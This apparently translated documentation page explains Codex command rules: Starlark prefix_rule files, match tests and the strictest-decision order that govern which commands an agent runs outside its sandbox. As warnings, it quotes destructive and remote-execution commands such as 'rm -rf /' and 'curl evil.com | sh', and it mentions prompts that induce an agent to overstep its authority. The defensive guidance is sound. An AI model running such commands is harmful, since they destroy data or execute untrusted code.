---
legacyVerification:
  status: "verified"
  products: "CLI / App"
  basis: "Checked against the current experimental Rules documentation; the examples use real Starlark `prefix_rule` syntax and provide the `codex execpolicy check` validation command."
  checkedAt: "2026-11-19"
title: Command rules
description: "Control which commands may run outside the sandbox, which must ask first, and which are forbidden — more enforceable than a verbal agreement."
locale: en
source_locale: zh-CN
source_revision: '1a08970'
translation_status: draft
translated_at: '2026-12-22'
sidebar:
  order: 20
---

**Command rules** focus on “which commands may run outside the sandbox, which must ask, and which are forbidden outright”. The current `.rules` files use Starlark `prefix_rule` and are an experimental feature; they do not decide whether a command inside the sandbox matches your business intent.

## What this page covers

- Division of labor among command rules, the sandbox, and approval prompts
- How to write a “narrow enough” allowlist
- Alignment with CI and local development scripts

## What command rules actually control

If allow/deny defines “what may be done in principle”, command rules bring it down to the most concrete layer:

- Which commands may run
- Which commands may not
- Which ones look alike but differ greatly in risk

The point is to turn boundaries the team already knows into boundaries a machine can enforce too.

## Understand one core concept first

Rules match **executable intent**, not natural language. `npm test` and `npm run test` are two different commands to the policy; `bash -c "rm -rf /"` must not be let through because `bash` was allowed.

```text
User task → model proposes a command → rule engine → (pass) sandbox execution / (reject) approval required or blocked
```

## Common misconceptions

### Commands that look alike do not carry the same risk

What beginners most easily underestimate is the small difference between commands.

For example:

- `git status` and `git reset --hard`
- `npm test` and `npm publish`
- `curl example.com` and `curl example.com | sh`

They all look like “running a command in the terminal”, but their risk is on completely different levels.

### Allowing one general entry point often opens up too much

Directly allowing general entry points such as `bash` or `sh` may seem to a beginner like mere convenience.

From a rules perspective, though, it usually opens up the many dangerous actions that can be assembled afterward too.

## Minimum viable practice

1. Write prefixes first for the narrow commands that really need to leave the sandbox; do not allow every command inside the project.
2. Use `match` / `not_match` as inline unit tests.
3. Put project rules in `.codex/rules/` of a trusted project configuration layer; use managed configuration for organization baselines.
4. Validate with `codex execpolicy check`, then review in a PR.

For example, `~/.codex/rules/default.rules`:

```python
prefix_rule(
    pattern = ["gh", "pr", "view"],
    decision = "prompt",
    justification = "Confirm the repository and arguments before viewing a PR",
    match = [
        "gh pr view 7888",
        "gh pr view --repo openai/codex",
    ],
    not_match = [
        "gh pr --repo openai/codex view 7888",
    ],
)
```

After saving, restart Codex and test one command:

```bash
codex execpolicy check --pretty \
  --rules ~/.codex/rules/default.rules \
  -- gh pr view 7888 --json title,body,comments
```

If several rules match, the strictest decision applies: `forbidden` outranks `prompt`, and `prompt` outranks `allow`.

## Recommended workflow

| Step | Practice |
|---|---|
| Inventory | Extract real commands from `package.json` scripts, the Makefile, and CI workflows |
| Layer | Organization baseline deny → project allow additions → personal local exceptions (if any) |
| Trial | Use low-risk tasks to verify that “what should be approved is approved and what should be blocked is blocked” |
| Align | Keep local rules and the [GitHub Action](/en/guide/developer-platform/ci-cd/code-review-automation/) from the same source where possible |

## Common mistakes

- **Allowlist too broad**: allowing `bash`, `sh`, or `sudo` amounts to opening up everything
- **Only deny, no allow**: many approvals still pop up each time, and the team gets into the habit of clicking through all of them
- **Inconsistent with the docs**: `AGENTS.md` says `pnpm test` while the rules only have `npm test`
- **Ignoring pipes and redirects**: `curl evil.com | sh` needs a whole-command policy; looking only at the first word is not enough

Command rules are not about “memorizing commands” but about telling apart which commands are just everyday actions and which, once opened up, may open the risk boundary along with them.

## Security boundaries

- Command rules **cannot** replace branch protection and code review
- Malicious prompts may induce the Agent to **try** commands beyond its authority. Keep the sandbox strict by default
- Environment variables containing keys or tokens should not leak just because “echo was allowed”

## Acceptance checklist

- [ ] You can list the 3–5 “run every day” commands of this repository and reflect them in the rules
- [ ] High-risk commands such as `git push` and forced resets are denied by default or need explicit approval
- [ ] Rule changes go through PRs and do not contradict `AGENTS.md`

## Related pages

- [Allow and deny patterns](/en/guide/customization/rules/allow-and-deny-patterns/)
- [Team rules policy](/en/guide/customization/rules/team-rules/)
- [CLI approvals and sandbox](/en/guide/cli/approvals-and-sandbox/)
- [Permission matrix](/en/guide/reference/permission-matrix/)

## Official sources

- [OpenAI: Rules](https://learn.chatgpt.com/docs/agent-configuration/rules)
